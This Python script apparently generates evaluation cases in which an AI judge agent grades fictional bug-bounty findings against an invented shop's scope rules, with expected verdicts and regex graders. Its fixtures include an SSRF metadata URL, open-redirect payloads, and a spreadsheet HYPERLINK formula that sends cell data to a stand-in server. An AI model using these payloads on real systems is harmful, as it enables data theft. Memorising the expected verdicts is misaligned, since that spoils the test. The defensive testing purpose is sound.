"""Generate the evidence-judge eval cases. Run from the repo root: python evals/generate.py"""

from pathlib import Path

ROOT = Path("evals")

RULES = """# Program Rules: Acme Shop (fictional eval program)

## In scope
- app.example.com (customer web app)
- api.example.com (public API)

## Out of scope
- status.example.com
- legacy.example.com (legacy merchant portal). Tenant isolation on the legacy portal is enforced by the
  reverse proxy and is considered out of scope.
- Third-party payment widget

## Not eligible
- Missing security headers, clickjacking, self-XSS, rate limiting
- Information that the user's role can already see in the product UI

## Rules
- Use test accounts you create yourself. No DoS.
"""

THREAT = """# Threat Model

## Component trust map
- Customer web app (app.example.com): UNTRUSTED (attack target)
- Public API (api.example.com): UNTRUSTED (attack target)
- Admin console: TRUSTED (Acme staff only, behind SSO)
- Legacy merchant portal (legacy.example.com): out of scope
"""

SCOPE = """{
  "enforce": true,
  "inScope": ["app.example.com", "api.example.com"],
  "outOfScope": ["status.example.com", "legacy.example.com"],
  "denyUnlisted": ["example.com", "*.example.com"],
  "uaTag": "BugBounty-evals"
}
"""

TABLE_HEAD = """| ID | Class | Shard / artifact | Trust boundary | Confidence | Status |
|----|-------|------------------|----------------|------------|--------|
"""
LOG_HEAD = """| ID | Test run | Negative control | Result | Artifact ref |
|----|----------|------------------|--------|--------------|
"""


def case_file(facts, row, dossier, log):
    return (
        "# Case File\n\n## 1. Facts\n"
        + facts
        + "\n\n## 2. Hypotheses\n"
        + TABLE_HEAD
        + row
        + "\n\n## 3. Evidence dossiers\n"
        + dossier
        + "\n\n## 4. Validation log\n"
        + LOG_HEAD
        + log
        + "\n"
    )


PROVEN_FACTS = (
    "- Orders are fetched with GET /api/orders/{id}. Order IDs are sequential integers and appear on\n"
    "  order confirmation pages."
)
PROVEN_ROW = "| H-001 | authz | orders API | account | high | confirmed |"
PROVEN_DOSSIER = """### H-001 - Cross-account order read on GET /api/orders/{id}
- Affected asset / trust boundary: api.example.com (UNTRUSTED), between customer accounts
- Preconditions: attacker has any customer account; no other privilege
- Attacker control of input: the order ID in the path
- Attacker control of resource/object: order IDs are sequential, so other customers' IDs are predictable
- Expected observation if vulnerable: account A receives account B's order details
- Best benign alternative explanation: the API returns only the caller's own orders, or an error
- Validation result + artifacts (both accounts are the researcher's own test accounts):
  - Negative controls: poc/h001-controls.txt (A reads own order 1001: 200; anonymous on 1002: 401;
    B reads own order 1002: 200 with "Test User B")
  - Discriminating test: poc/h001-a-reads-b.txt (A's session reads 1002: 200 with "Test User B" and
    B's test address; reproduced twice)
- Status: confirmed"""
PROVEN_LOG = (
    "| H-001 | A reads B's order 1002 | poc/h001-controls.txt | B's data returned to A | poc/h001-a-reads-b.txt |"
)
PROVEN_POC = {
    "poc/h001-controls.txt": """# Control 1 - 2026-10-20T10:12:51Z - session: account A
GET /api/orders/1001 HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>

HTTP/1.1 200 OK
Content-Type: application/json

{"id":1001,"customer":"Test User A","shipping_address":"1 Sample Road, Testville"}

# Control 2 - 2026-10-20T10:13:20Z - no session
GET /api/orders/1002 HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals

HTTP/1.1 401 Unauthorized

# Control 3 - 2026-10-20T10:13:44Z - session: account B
GET /api/orders/1002 HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account B, redacted>

HTTP/1.1 200 OK
Content-Type: application/json

{"id":1002,"customer":"Test User B","shipping_address":"12 Example Street, Testville"}
""",
    "poc/h001-a-reads-b.txt": """# Test - 2026-10-20T10:14:03Z - session: account A (same cookie as control 1)
GET /api/orders/1002 HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>

HTTP/1.1 200 OK
Content-Type: application/json

{"id":1002,"customer":"Test User B","shipping_address":"12 Example Street, Testville"}

# Reproduced - 2026-10-20T10:16:40Z - same session, same request, same response body
""",
}


# The prompt asks for one verdict line; a case graded on more than the verdict asks for the notes too.
NOTES = "Then list the judge's notes for the case file and for the report, if any. "

CASES = {
    "judge-rejects-reachability-only": dict(
        expect="reject",
        tags=["judge", "slop"],
        desc="An authorization finding whose only evidence is a 200 status with no foreign data.",
        file=case_file(
            "- Orders are fetched with GET /api/orders/{id}. Order IDs are sequential integers.",
            "| H-001 | authz | orders API | account | high | confirmed |",
            """### H-001 - Cross-account access on the order endpoint
- Affected asset / trust boundary: api.example.com, between customer accounts
- Preconditions: attacker has a customer account (account A)
- Expected observation if vulnerable: account A receives account B's order data
- Best benign alternative explanation: the endpoint answers 200 for any ID but only returns data the caller owns
- Validation result + artifacts:
  - Negative control: A requests /api/orders/1001 (A's own order): 200, body contains A's order details
  - Test: A requests /api/orders/1002 (B's order): 200, body is {"status":"ok"}
- Status: confirmed""",
            "| H-001 | A requests B's order 1002 | A requests own order | 200 OK | poc/h001.txt (status line only) |",
        ),
    ),
    "judge-rejects-reachable-without-primitive": dict(
        expect="reject",
        tags=["judge", "slop"],
        desc="An SSRF claim whose internal URL was accepted and saved, but never shown to be fetched.",
        file=case_file(
            "- Customers set an order webhook URL with PUT /api/settings/webhook. The app POSTs order events to it.",
            "| H-001 | ssrf | webhook settings | egress | high | confirmed |",
            """### H-001 - SSRF to the cloud metadata service through the order webhook
- Affected asset / trust boundary: api.example.com (UNTRUSTED), server-side requests
- Preconditions: attacker has a customer account
- Attacker control of input: the webhook URL
- Expected observation if vulnerable: the server sends a request to an internal address the attacker chose
- Best benign alternative explanation: the URL is stored as text and the webhook sender's egress proxy blocks
  internal ranges
- Validation result + artifacts:
  - PUT /api/settings/webhook with {"url": "http://169.254.169.254/latest/meta-data/"}: 200, {"saved": true}
  - GET /api/settings/webhook returns the metadata URL, so the server accepts internal targets
- Status: confirmed""",
            "| H-001 | webhook set to 169.254.169.254 | webhook set to a public URL | 200 saved | poc/h001.txt |",
        ),
    ),
    "judge-rejects-lab-only-poc": dict(
        expect="reject",
        tags=["judge", "scope"],
        desc="A cross-account read reproduced only on a local build of the app, never on the in-scope host.",
        file=case_file(
            "- The customer web app is open source. The researcher runs it locally with Docker (127.0.0.1:8080) to\n"
            "  follow its code paths.\n"
            "- Orders are fetched with GET /api/orders/{id}. Order IDs are sequential integers.",
            "| H-001 | authz | orders API | account | high | confirmed |",
            """### H-001 - Cross-account order read on GET /api/orders/{id}
- Affected asset / trust boundary: api.example.com (UNTRUSTED), between customer accounts
- Preconditions: attacker has any customer account; no other privilege
- Attacker control of input: the order ID in the path
- Attacker control of resource/object: order IDs are sequential, so other customers' IDs are predictable
- Code path: OrderController.show loads the order by id and never compares order.customer_id to the session
- Expected observation if vulnerable: account A receives account B's order details
- Best benign alternative explanation: an ownership check outside the controller (gateway or middleware)
- Validation result + artifacts (both accounts are the researcher's own test accounts):
  - Negative controls: poc/h001-controls.txt (A reads own order 1001: 200; anonymous on 1002: 401)
  - Discriminating test: poc/h001-a-reads-b.txt (A's session reads 1002: 200 with "Test User B")
- Status: confirmed""",
            "| H-001 | A reads B's order 1002 | poc/h001-controls.txt "
            "| B's data returned to A | poc/h001-a-reads-b.txt |",
        ),
        extra={
            "poc/h001-controls.txt": """# Control 1 - 2026-11-10T09:02:11Z - session: account A
GET /api/orders/1001 HTTP/1.1
Host: 127.0.0.1:8080
Cookie: session=<account A, redacted>

HTTP/1.1 200 OK
Content-Type: application/json

{"id":1001,"customer":"Test User A","shipping_address":"1 Sample Road, Testville"}

# Control 2 - 2026-11-10T09:02:40Z - no session
GET /api/orders/1002 HTTP/1.1
Host: 127.0.0.1:8080

HTTP/1.1 401 Unauthorized
""",
            "poc/h001-a-reads-b.txt": """# Test - 2026-11-10T09:03:05Z - session: account A
GET /api/orders/1002 HTTP/1.1
Host: 127.0.0.1:8080
Cookie: session=<account A, redacted>

HTTP/1.1 200 OK
Content-Type: application/json

{"id":1002,"customer":"Test User B","shipping_address":"12 Example Street, Testville"}

# Reproduced - 2026-11-10T09:05:52Z - same session, same request, same response body
""",
        },
    ),
    "judge-rejects-already-obtainable": dict(
        expect="reject",
        tags=["judge", "slop"],
        desc="A disclosure of data the same role already sees in the product UI.",
        file=case_file(
            "- The Team page in the web app lists every teammate's name and email to all members of the team.",
            "| H-001 | info disclosure | team API | team member | medium | confirmed |",
            """### H-001 - Teammate emails exposed by /api/team/members
- Affected asset / trust boundary: api.example.com, member role
- Preconditions: attacker is a regular member of the team
- Expected observation if vulnerable: a member can read teammates' emails
- Best benign alternative explanation: members are meant to see teammates' emails
- Validation result + artifacts:
  - Member account C requests /api/team/members: 200, JSON with names and emails of the 4 teammates
- Status: confirmed""",
            "| H-001 | member lists team | anonymous gets 401 | emails returned | poc/h001.json |",
        ),
    ),
    "judge-rejects-out-of-scope-by-design": dict(
        expect="reject",
        tags=["judge", "scope"],
        desc="A well-evidenced cross-tenant read on an asset the program excludes by design.",
        file=case_file(
            "- Merchants manage their stores in the legacy portal at legacy.example.com.",
            "| H-001 | authz | legacy portal | tenant | high | confirmed |",
            """### H-001 - Cross-tenant store read in the legacy merchant portal
- Affected asset / trust boundary: legacy.example.com, between merchant tenants
- Preconditions: attacker owns a merchant tenant (tenant A)
- Expected observation if vulnerable: tenant A reads tenant B's store settings
- Best benign alternative explanation: none found
- Validation result + artifacts:
  - Negative control: tenant A reads its own settings: 200
  - Test: tenant A requests tenant B's settings: 200 with tenant B's settings (both are test tenants)
- Status: confirmed""",
            "| H-001 | A reads B's settings | A reads own settings | B's data returned | poc/h001.txt |",
        ),
    ),
    "judge-rejects-insider-precondition": dict(
        expect="reject",
        tags=["judge", "threat-model"],
        desc="A stored injection that requires staff access to a trusted admin console.",
        file=case_file(
            "- Order notes can be edited in the admin console, which only Acme staff can reach through SSO.",
            "| H-001 | xss | admin console | staff | medium | confirmed |",
            """### H-001 - Stored script injection in admin order notes
- Affected asset / trust boundary: admin console
- Preconditions: attacker is an Acme staff member with the admin role
- Expected observation if vulnerable: markup in a note renders for other staff viewing the order
- Best benign alternative explanation: none
- Validation result + artifacts:
  - Using a staff test account, a note containing an HTML test string rendered unescaped
- Status: confirmed""",
            "| H-001 | staff note with HTML | plain-text note | rendered unescaped | poc/h001.png |",
        ),
    ),
    "judge-needs-validation-missing-artifact": dict(
        expect="needs_validation",
        tags=["judge", "evidence"],
        desc="A plausible race condition with no captured discriminating artifact.",
        file=case_file(
            "- Single-use coupons are redeemed with POST /api/coupons/redeem.",
            "| H-001 | logic | coupons | account | medium | confirmed |",
            """### H-001 - Single-use coupon applied twice with parallel requests
- Affected asset / trust boundary: api.example.com, coupon redemption
- Preconditions: attacker has one single-use coupon on their own account
- Expected observation if vulnerable: two orders get the coupon discount
- Best benign alternative explanation: the second redemption is rejected, or only one order keeps the discount
- Validation result + artifacts:
  - Sent 20 parallel redeem requests from account A. It looked like the coupon was applied twice.
  - No responses or order totals were saved.
- Status: confirmed""",
            "| H-001 | 20 parallel redeems | single redeem | looked like 2 applied | (none) |",
        ),
    ),
    "judge-needs-validation-cited-artifact-missing": dict(
        expect="needs_validation",
        tags=["judge", "evidence"],
        desc="A convincing dossier whose cited evidence files don't exist in the workspace.",
        file=case_file(
            "- Orders are fetched with GET /api/orders/{id}. Order IDs are sequential integers and appear on\n"
            "  order confirmation pages.",
            "| H-001 | authz | orders API | account | high | confirmed |",
            """### H-001 - Cross-account order read on GET /api/orders/{id}
- Affected asset / trust boundary: api.example.com (UNTRUSTED), between customer accounts
- Preconditions: attacker has any customer account; no other privilege
- Attacker control of input: the order ID in the path
- Attacker control of resource/object: order IDs are sequential, so other customers' IDs are predictable
- Expected observation if vulnerable: account A receives account B's order details
- Best benign alternative explanation: the API returns only the caller's own orders, or an error
- Validation result + artifacts (both accounts are the researcher's own test accounts):
  - Negative control 1: A requests /api/orders/1001 (A's order): 200, A's name and address
  - Negative control 2: anonymous requests /api/orders/1002: 401
  - Negative control 3: B requests /api/orders/1002 (B's order): 200, "Test User B" and B's test address
  - Discriminating test: A's session requests /api/orders/1002: 200, body contains "Test User B" and
    B's test address. Reproduced twice. Requests and responses saved in poc/h001-*.txt
- Status: confirmed""",
            "| H-001 | A reads B's order 1002 | A own order; anon 401; B own order "
            "| B's data returned to A | poc/h001-a-reads-b.txt |",
        ),
    ),
    "judge-passes-proven-finding": dict(
        expect="pass",
        tags=["judge", "control"],
        desc="A cross-account read proven between two test accounts, with controls and saved artifacts. Should PASS.",
        file=case_file(PROVEN_FACTS, PROVEN_ROW, PROVEN_DOSSIER, PROVEN_LOG),
        extra=PROVEN_POC,
    ),
    # ---- session 03: the triager's criteria (layer order, never-submit, chains, severity, retraction, hygiene)
    "judge-needs-validation-layer-order": dict(
        expect="needs_validation",
        tags=["judge", "slop"],
        desc="A missing-authentication claim resting on validation errors that an anonymous malformed body got.",
        file=case_file(
            '- Refunds are requested with POST /api/refunds and a JSON body {"order_id": <integer>,\n'
            '  "reason": <text>}. The web app only calls it for logged-in customers.',
            "| H-001 | authz | refunds API | anonymous | high | confirmed |",
            """### H-001 - Missing authentication on POST /api/refunds
- Affected asset / trust boundary: api.example.com (UNTRUSTED), anonymous to customer
- Preconditions: none, no account needed
- Attacker control of input: the request body
- Expected observation if vulnerable: an anonymous request is processed by the refund handler
- Best benign alternative explanation: an authentication check that runs after input validation. Ruled out:
  the anonymous request gets the refund handler's own field errors, so it got past authentication
- Validation result + artifacts (poc/h001.txt):
  - Negative control: account A sends the body `{`: 400 {"error":"invalid JSON body"}
  - Test 1: no session, body `{`: 400 {"error":"invalid JSON body"}
  - Test 2: no session, body {"order_id":"abc"}: 400 {"error":"order_id must be an integer"}
  - A complete refund request without a session was not sent, to avoid creating a refund
- Status: confirmed
- Tentative severity: Critical (anyone can request a refund for any order)""",
            '| H-001 | anonymous POST, body `{` and order_id "abc" | account A, body `{` '
            "| same 400 errors | poc/h001.txt |",
        ),
        extra={
            "poc/h001.txt": """# Negative control - 2026-11-02T16:20:05Z - session: account A
POST /api/refunds HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>
Content-Type: application/json

{

HTTP/1.1 400 Bad Request
Content-Type: application/json

{"error":"invalid JSON body"}

# Test 1 - 2026-11-02T16:21:40Z - no session
POST /api/refunds HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Content-Type: application/json

{

HTTP/1.1 400 Bad Request
Content-Type: application/json

{"error":"invalid JSON body"}

# Test 2 - 2026-11-02T16:22:13Z - no session
POST /api/refunds HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Content-Type: application/json

{"order_id":"abc"}

HTTP/1.1 400 Bad Request
Content-Type: application/json

{"error":"order_id must be an integer"}
""",
        },
    ),
    "judge-rejects-never-submit-csv-injection": dict(
        expect="reject",
        tags=["judge", "slop"],
        desc="A formula injection in a CSV export that another test account opened, with no code execution shown.",
        file=case_file(
            "- Business customers share a team account. The team owner downloads every team order as a CSV file\n"
            "  from /account/team/orders.csv. The shipping name of an order is free text.",
            "| H-001 | injection | team orders export | team member to owner | medium | confirmed |",
            """### H-001 - Formula injection in the team orders CSV export
- Affected asset / trust boundary: app.example.com (UNTRUSTED), from a team member to the team owner
- Preconditions: the attacker is a member of the victim's team (test accounts: A is a member, B the owner)
- Attacker control of input: the shipping name of A's own order
- Expected observation if vulnerable: the formula reaches B's export unescaped and the spreadsheet evaluates it
- Best benign alternative explanation: the export escapes cells that start with = + - @. Ruled out: the cell
  is exported as typed
- Validation result + artifacts:
  - A sets the shipping name of order 1001 to =HYPERLINK("https://hunter.example.net/c?d="&C3,"Track order"):
    poc/h001-set-name.txt
  - B downloads /account/team/orders.csv: the cell holds the formula unescaped: poc/h001-export.csv
  - B opens the file in a spreadsheet app, which shows the cell as a "Track order" link. Clicking it sent
    cell C3 (another order's total) to the hunter's server: poc/h001-hunter-log.txt
- Status: confirmed
- Tentative severity: Medium (data exfiltration from the team owner's spreadsheet)""",
            "| H-001 | formula in A's shipping name, B exports | plain shipping name | formula exported, "
            "link sent C3 | poc/h001-export.csv, poc/h001-hunter-log.txt |",
        ),
        extra={
            "poc/h001-set-name.txt": """# 2026-11-03T11:02:44Z - session: account A (team member)
PATCH /api/orders/1001 HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>
Content-Type: application/json

{"shipping_name":"=HYPERLINK(\\"https://hunter.example.net/c?d=\\"&C3,\\"Track order\\")"}

HTTP/1.1 200 OK
""",
            "poc/h001-export.csv": """order_id,shipping_name,total
1001,"=HYPERLINK(""https://hunter.example.net/c?d=""&C3,""Track order"")",19.00
1002,Test User B,42.50
""",
            "poc/h001-hunter-log.txt": """# hunter.example.net access log (the researcher's own server)
2026-11-03T11:09:12Z GET /c?d=42.5 from the test machine where account B opened the export
""",
        },
    ),
    "judge-needs-validation-chain-required": dict(
        expect="needs_validation",
        tags=["judge", "chain"],
        desc="An open redirect alone, on an app whose OAuth sign-in could carry it into a code leak not yet tested.",
        file=case_file(
            '- Sign-in uses "Sign in with Acme ID" (OAuth 2.0 authorization code flow). The authorize requests seen\n'
            "  during recon use redirect_uri=https://app.example.com/login/callback. Whether other paths under\n"
            "  app.example.com are accepted as redirect_uri was not tested.\n"
            "- GET /login?next=<url> sends a logged-in user on to <url>.",
            "| H-001 | open redirect | login | none | medium | confirmed |",
            """### H-001 - Open redirect on /login?next=
- Affected asset / trust boundary: app.example.com (UNTRUSTED)
- Preconditions: the victim opens a link; the attacker needs no account
- Attacker control of input: the next parameter
- Expected observation if vulnerable: the app sends the browser to an external host the attacker chose
- Best benign alternative explanation: next only accepts relative paths. Ruled out by the test below
- Validation result + artifacts (poc/h001.txt):
  - Negative control: /login?next=/account: 302, Location: /account
  - Test: account A, logged in, opens /login?next=https://hunter.example.net/landing: 302,
    Location: https://hunter.example.net/landing
- Status: confirmed
- Tentative severity: Medium (phishing)""",
            "| H-001 | next=https://hunter.example.net/landing | next=/account | 302 to the hunter's host "
            "| poc/h001.txt |",
        ),
        extra={
            "poc/h001.txt": """# Negative control - 2026-11-04T09:30:02Z - session: account A
GET /login?next=/account HTTP/1.1
Host: app.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>

HTTP/1.1 302 Found
Location: /account

# Test - 2026-11-04T09:30:41Z - session: account A
GET /login?next=https://hunter.example.net/landing HTTP/1.1
Host: app.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>

HTTP/1.1 302 Found
Location: https://hunter.example.net/landing
""",
        },
    ),
    "judge-severity-from-evidence": dict(
        expect="pass",
        tags=["judge", "severity"],
        desc="A proven cross-account read whose dossier claims read and write, scored from the evidence (read only).",
        file=case_file(
            PROVEN_FACTS,
            PROVEN_ROW,
            PROVEN_DOSSIER
            + "\n- Tentative severity: High 8.1, CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N (the attacker can read"
            "\n  and change any customer's order)",
            PROVEN_LOG,
        ),
        extra=PROVEN_POC,
        ask="If H-001 passes, also write a line `SEVERITY H-001: <CVSS 3.1 vector>` just before the last line. ",
        detail=r"SEVERITY H-001:[^\n]*I:N",
    ),
    "judge-retracts-failed-retest": dict(
        expect="reject",
        tags=["judge", "retraction"],
        desc="A finding that passed the judge, then failed a fresh-session re-test, so it is retracted on the record.",
        file=case_file(
            PROVEN_FACTS,
            PROVEN_ROW,
            PROVEN_DOSSIER
            + """
- Judge verdict on 2026-10-20: PASS. Not submitted yet.
- Re-test before submission (2026-10-22, fresh browser profile, new login as A): A reads own order 1001: 200;
  A requests 1002: 403 {"error":"forbidden"}, twice (poc/h001-retest.txt). On 2026-10-20 account B was also
  logged in, in another tab of the same browser profile.""",
            PROVEN_LOG + "\n| H-001 | re-test, fresh login as A, reads 1002 | A reads own 1001 "
            "| 403 forbidden, twice | poc/h001-retest.txt |",
        ),
        extra={
            **PROVEN_POC,
            "poc/h001-retest.txt": """# Re-test 1 - 2026-10-22T08:40:12Z - fresh browser profile, new login as account A
GET /api/orders/1001 HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>

HTTP/1.1 200 OK
Content-Type: application/json

{"id":1001,"customer":"Test User A","shipping_address":"1 Sample Road, Testville"}

GET /api/orders/1002 HTTP/1.1
Host: api.example.com
User-Agent: Mozilla/5.0 BugBounty-evals
Cookie: session=<account A, redacted>

HTTP/1.1 403 Forbidden
Content-Type: application/json

{"error":"forbidden"}

# Re-test 2 - 2026-10-22T08:42:30Z - same session, same request: 403 {"error":"forbidden"}
""",
        },
        ask=NOTES,
        detail=r"[Rr]etract|RETRACT|[Ww]ithdr|[Rr]evok|[Oo]verturn",
    ),
    "judge-flags-unredacted-evidence": dict(
        expect="pass",
        tags=["judge", "hygiene"],
        desc="A proven cross-account read whose saved requests show live session cookies, to pass with them flagged.",
        file=case_file(PROVEN_FACTS, PROVEN_ROW, PROVEN_DOSSIER, PROVEN_LOG),
        extra={
            path: text.replace("<account A, redacted>", "8c1f3a9e2b7d").replace("<account B, redacted>", "5e0b7c2a9d4f")
            for path, text in PROVEN_POC.items()
        },
        ask=NOTES,
        detail=r"[Rr]edact|REDACT|[Mm]ask|[Pp]laceholder|[Ss]crub",
    ),
}

# Real workspaces carry these reference docs; the judge reads them, so every fixture gets a copy.
REFERENCE = {
    f"reference/{name}": (Path(__file__).resolve().parent.parent / "reference" / name).read_text(encoding="utf-8")
    for name in ("vuln-class-gotchas.md", "cvss-cheat-sheet.md")
}

PROMPT = """---
description: {desc}
max_turns: 20
timeout_seconds: 600
allowed_tools: [Read, Glob, Grep, Agent]
---

Before I write a report, judge finding H-001 in this engagement workspace. The files are in the current
directory: notes/case-file.md, notes/program-rules.md and notes/threat-model.md. Use the bountyproof judge
agent if you have it. {ask}Finish with exactly one line in the form `JUDGE H-001: PASS`,
`JUDGE H-001: NEEDS_VALIDATION` or `JUDGE H-001: DISCARD`.
"""

VERDICTS = {
    "pass": r"JUDGE H-001:\s*`?PASS",
    "needs_validation": r"JUDGE H-001:\s*`?NEEDS_VALIDATION",
    "reject": r"JUDGE H-001:\s*`?(NEEDS_VALIDATION|DISCARD)",
}


def heredoc(path, text):
    return f"mkdir -p \"$(dirname '{path}')\"\ncat > '{path}' <<'BP_EOF'\n{text.rstrip()}\nBP_EOF\n"


def write(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8", newline="\n")


for name, c in CASES.items():
    assert ": " not in c["desc"], f"{name}: the description goes unquoted into YAML frontmatter"
    d = ROOT / name
    script = "#!/usr/bin/env bash\n# Seeds the fictional engagement workspace for this case.\nset -euo pipefail\n"
    files = {
        "notes/program-rules.md": RULES,
        "notes/threat-model.md": THREAT,
        "notes/scope.json": SCOPE,
        "notes/case-file.md": c["file"],
        **REFERENCE,
        **c.get("extra", {}),
    }
    for rel, text in files.items():
        script += heredoc(rel, text)
    write(d / "scaffold.sh", script)
    write(
        d / "case.yaml",
        f'schema_version: "1.1"\nname: {name}\ntags: [{", ".join(c["tags"])}]\n'
        f'expected_outcome: "{c["expect"]}"\ncontext:\n  scaffold_script: scaffold.sh\n',
    )
    write(d / "prompt.md", PROMPT.format(desc=c["desc"], ask=c.get("ask", "")))
    write(
        d / "graders" / "verdict.md",
        f"---\ntype: regex\ntarget: last_message\npattern: '{VERDICTS[c['expect']]}'\nweight: 3\n---\n",
    )
    if c["expect"] != "pass":
        write(
            d / "graders" / "no-pass.md",
            f"---\ntype: regex\ntarget: last_message\npattern: '{VERDICTS['pass']}'\nmatch: not_contains\n---\n",
        )
    if c.get("detail"):  # what the verdict alone can't show: the severity, a retraction, a redaction
        write(
            d / "graders" / "detail.md",
            f"---\ntype: regex\ntarget: last_message\npattern: '{c['detail']}'\n---\n",
        )
    write(
        d / "graders" / "used-judge.md",
        "---\ntype: tool_used\ntool: Agent\ninput_match: 'bountyproof:judge'\narm: with-only\n---\n",
    )

print("\n".join(sorted(str(p) for p in ROOT.rglob("*") if p.is_file())))
